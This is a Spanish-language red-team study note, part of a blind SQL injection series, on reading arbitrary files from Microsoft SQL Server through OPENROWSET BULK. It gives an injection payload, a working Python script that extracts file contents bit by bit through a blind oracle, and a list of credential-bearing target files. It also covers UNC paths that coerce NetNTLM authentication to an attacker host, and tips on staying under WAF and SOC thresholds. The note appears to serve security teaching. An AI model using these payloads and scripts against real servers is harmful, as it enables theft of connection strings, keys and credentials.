---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Enumeracion
Descripción: "Leer ficheros arbitrarios del servidor MSSQL con OPENROWSET BULK: el equivalente a LOAD_FILE, reutilizando el oráculo ciego"
Fecha de actualización: 2026-12-14
Nota previa: "[[11 - MSSQL robo de hashes NetNTLM]]"
Nota siguiente: "[[13 - Herramientas para Blind SQLi]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
Con los permisos adecuados, una SQLi en MSSQL permite leer ficheros arbitrarios del servidor —el equivalente al [[07 - Lectura de archivos|`LOAD_FILE` de MySQL]]—. La función es `OPENROWSET` con una operación `BULK`, y la lectura a ciegas reutiliza el [[03 - Diseño del oráculo booleano|oráculo]] que ya tenemos.

# `OPENROWSET` con `BULK`

`OPENROWSET(BULK '<ruta>', SINGLE_CLOB)` carga el contenido de un fichero como una columna (`BulkColumn`):

```sql
-- Longitud del fichero
SELECT LEN(BulkColumn) FROM OPENROWSET(BULK 'C:\Windows\System32\flag.txt', SINGLE_CLOB) AS x
-- Contenido del fichero
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\Windows\System32\flag.txt', SINGLE_CLOB) AS x
```

<mark style="background: #ADCCFFA6;">El modo determina el tipo de dato leído</mark>: `SINGLE_CLOB` (texto ASCII, `varchar`), `SINGLE_NCLOB` (`nvarchar`, para Unicode/UTF-16) y `SINGLE_BLOB` (`varbinary`, para binarios).

> [!warning]+
> `OPENROWSET(BULK ...)` también acepta **rutas UNC**: `OPENROWSET(BULK '\\10.10.15.2\x\f', SINGLE_CLOB)`. Eso significa que intentar leer un fichero de un share remoto dispara la misma [[11 - MSSQL robo de hashes NetNTLM|coerción de autenticación]] que `xp_dirtree` — un efecto secundario útil, y una razón por la que `ADMINISTER BULK OPERATIONS` es un permiso más peligroso de lo que parece.

# Comprobar permisos

Cualquier usuario puede usar `OPENROWSET`, pero las operaciones `BULK` exigen `ADMINISTER BULK OPERATIONS` (a nivel de servidor) o `ADMINISTER DATABASE BULK OPERATIONS` (a nivel de base, desde SQL Server 2017). Se verifica con `fn_my_permissions`:

```sql
maria' AND (SELECT COUNT(*) FROM fn_my_permissions(NULL,'DATABASE')
  WHERE permission_name IN ('ADMINISTER BULK OPERATIONS','ADMINISTER DATABASE BULK OPERATIONS'))>0;--
```

> [!important]+
> Un gotcha de configuración que invalida la técnica aunque tengas el permiso: `OPENROWSET` depende de la opción de servidor **`Ad Hoc Distributed Queries`**, que está **deshabilitada por defecto** desde hace varias versiones. Si está apagada, la consulta falla con un error específico (`SQL Server blocked access to STATEMENT 'OpenRowset/OpenDatasource'`), no con un `NULL` — y reactivarla requiere `sysadmin` (`sp_configure 'Ad Hoc Distributed Queries',1`), con lo que, si pudieras, probablemente usarías `xp_cmdshell`.

# Antes de leer: descubrir la ruta

No puedes leer un fichero cuyo nombre no conoces, y `OPENROWSET` no lista directorios. Las vías para obtener rutas, por orden de coste:

| Vía | Qué da | Coste |
| - | - | - |
| Mensaje de error de la aplicación | La ruta física del `wwwroot` en un stacktrace de .NET | Cero |
| `SELECT physical_name FROM sys.master_files` | <mark style="background: #ADCCFFA6;">La ruta del directorio de datos de SQL Server</mark>, y por tanto la unidad y la estructura | Una consulta, sin permisos especiales |
| `SERVERPROPERTY('InstanceDefaultDataPath')` | Lo mismo, más directo | Una consulta |
| `xp_dirtree '<ruta>', 1, 1` | Listado recursivo de directorios y ficheros | Requiere privilegios elevados |
| `OPENROWSET` sobre un candidato | Confirma existencia: error distinto si no existe | Una consulta por candidato |

<mark style="background: #FFB8EBA6;">`sys.master_files` es la consulta que casi nadie hace y la más barata</mark>: devuelve rutas como `D:\MSSQL\DATA\amdonuts.mdf`, lo que te dice en qué unidad vive la instancia y si el despliegue es estándar (`C:\Program Files\Microsoft SQL Server\...`) o a medida. A partir de ahí, `C:\inetpub\wwwroot` deja de ser una suposición ciega.

# Leer el fichero a ciegas

Como no vemos la salida, se adapta el script de [[04 - Extracción de datos boolean-based|extracción boolean]] (con [[05 - Optimización de la extracción|bisección]]) para que el "dato" sea el contenido del fichero. La longitud también se biseca:

```python
import sys
file_path = 'C:\\inetpub\\wwwroot\\web.config'
SRC = f"OPENROWSET(BULK '{file_path}', SINGLE_CLOB)"

# Longitud del contenido, por bisección
lo, hi = 0, 1 << 20
while lo < hi:
    mid = (lo + hi) // 2
    if oracle(f"(SELECT LEN(BulkColumn) FROM {SRC} AS x) > {mid}"):
        lo = mid + 1
    else:
        hi = mid
length = lo
print(f"[*] File length = {length}")

# Volcado por bisección (alfabeto completo: un web.config trae símbolos)
print("[*] File = ", end='')
for i in range(1, length + 1):
    lo, hi = 0, 127
    while lo < hi:
        mid = (lo + hi) // 2
        q = f"(SELECT ASCII(SUBSTRING(BulkColumn,{i},1)) FROM {SRC} AS x) > {mid}"
        if oracle(q):
            lo = mid + 1
        else:
            hi = mid
    print(chr(lo), end=''); sys.stdout.flush()
print()
```

<mark style="background: #8000E1A6;">La única diferencia con volcar una columna de la base de datos es la consulta interna</mark>: en lugar de `SELECT password FROM users`, leemos `BulkColumn` del fichero. El oráculo, la longitud y el algoritmo son idénticos —la demostración de por qué construir buenos helpers reutilizables compensa—.

> [!info]+
> **Ficheros de alto valor en MSSQL/Windows**, por rentabilidad:
> - `C:\inetpub\wwwroot\web.config` y `appsettings.json` → cadenas de conexión con credenciales, claves de máquina de ASP.NET (que habilitan ataques de ViewState).
> - Código fuente en `wwwroot` → caja negra a caja blanca.
> - `C:\Windows\Panther\Unattend.xml`, `sysprep.inf` → credenciales de despliegue en base64.
> - `C:\ProgramData\...\*.config` de la propia app.
> - La clave privada de un certificado, si conoces su ruta.
>
> <mark style="background: #FFB8EBA6;">Si el contenido sale truncado o con caracteres intercalados con nulos (ficheros UTF-16 o con BOM, como muchos `web.config` de IIS), cambia a `SINGLE_NCLOB`</mark>: estás leyendo bytes Unicode como si fueran ASCII.

> [!warning]+
> La lectura por bisección a ciegas es **lenta** (7 peticiones por carácter); un `web.config` de varios KB son miles de peticiones y bastante tiempo. Si además tienes [[10 - MSSQL ejecución de comandos con xp_cmdshell|RCE]], `xp_cmdshell 'type C:\...\web.config'` exfiltrado por [[09 - Exfiltración Out-of-Band por DNS|OOB]] es mucho más rápido. Y si tienes `BULK` pero no RCE, considera leer solo la parte del fichero que te interesa con `SUBSTRING` acotado, no el fichero entero. Elige el canal según los privilegios y el tamaño del objetivo.

# Binarios y lecturas parciales

Para un fichero binario, `SINGLE_CLOB` corrompe el contenido: hay que usar `SINGLE_BLOB` y convertir a hexadecimal, igual que en la extracción de cualquier dato binario:

```sql
SELECT CONVERT(varchar(max), BulkColumn, 2)
FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\bin\App.dll', SINGLE_BLOB) AS x
```

El estilo `2` de `CONVERT` produce hexadecimal **sin** el prefijo `0x`, que es lo que quieres para reensamblar con `xxd -r -p`.

## La aritmética que decide el canal

Es el cálculo que hay que hacer **antes** de lanzar el volcado:

| Técnica | Peticiones por carácter | `web.config` de 4 kB |
| - | - | - |
| Bisección sobre 127 valores | 7 | ~28.000 |
| `--multi-bit` o lectura por bloques | 2-3 | ~10.000 |
| OOB por DNS con `xp_dirtree` | <mark style="background: #FFB86CA6;">~1 por bloque de 30-50 bytes</mark> | ~100 |
| `xp_cmdshell 'type ...'` + OOB | 1 por bloque | decenas |

<mark style="background: #FF5582A6;">Veintiocho mil peticiones es un escaneo que cualquier WAF corta y cualquier SOC ve</mark>. La conclusión práctica: la lectura ciega carácter a carácter es para **fragmentos**, no para ficheros.

Por eso la técnica de verdad es la lectura acotada: localiza primero la parte que te interesa y extrae solo esa.

```sql
-- ¿Dónde está la cadena de conexión dentro del fichero?
SELECT CHARINDEX('connectionString', BulkColumn)
FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) AS x

-- Extraer 200 caracteres desde ahí, no los 4.000 del fichero
SELECT SUBSTRING(BulkColumn, 1842, 200)
FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) AS x
```

<mark style="background: #8000E1A6;">Bisecar `CHARINDEX` cuesta ~20 peticiones y reduce el volcado de 28.000 a 1.400</mark>. Es el mismo principio que guía toda la extracción ciega: cada pregunta debe eliminar la mayor cantidad posible de espacio de búsqueda, y preguntar *dónde está el dato* elimina mucho más que preguntar *qué carácter es el siguiente*.

Cubiertas las técnicas manuales, el cierre del módulo repasa las herramientas que automatizan todo esto: [[13 - Herramientas para Blind SQLi]].

> [!info]+ Fuentes
> - [Microsoft Learn — `OPENROWSET`](https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql) (`BULK`, modos `SINGLE_CLOB`/`NCLOB`/`BLOB`, permiso `ADMINISTER BULK OPERATIONS`)
> - [Microsoft Learn — `Ad Hoc Distributed Queries`](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/ad-hoc-distributed-queries-server-configuration-option) (deshabilitado por defecto)
> - [Microsoft Learn — `fn_my_permissions`](https://learn.microsoft.com/en-us/sql/relational-databases/system-functions/sys-fn-my-permissions-transact-sql)
> - [Microsoft Learn — `sys.master_files`](https://learn.microsoft.com/en-us/sql/relational-databases/system-catalog-views/sys-master-files-transact-sql) y [`SERVERPROPERTY`](https://learn.microsoft.com/en-us/sql/t-sql/functions/serverproperty-transact-sql) (descubrimiento de rutas)
> - [Microsoft Learn — `CAST` y `CONVERT`](https://learn.microsoft.com/en-us/sql/t-sql/functions/cast-and-convert-transact-sql) (estilo `2` para hexadecimal sin prefijo `0x`) y [`CHARINDEX`](https://learn.microsoft.com/en-us/sql/t-sql/functions/charindex-transact-sql)
> - Consultado 2026-12-14
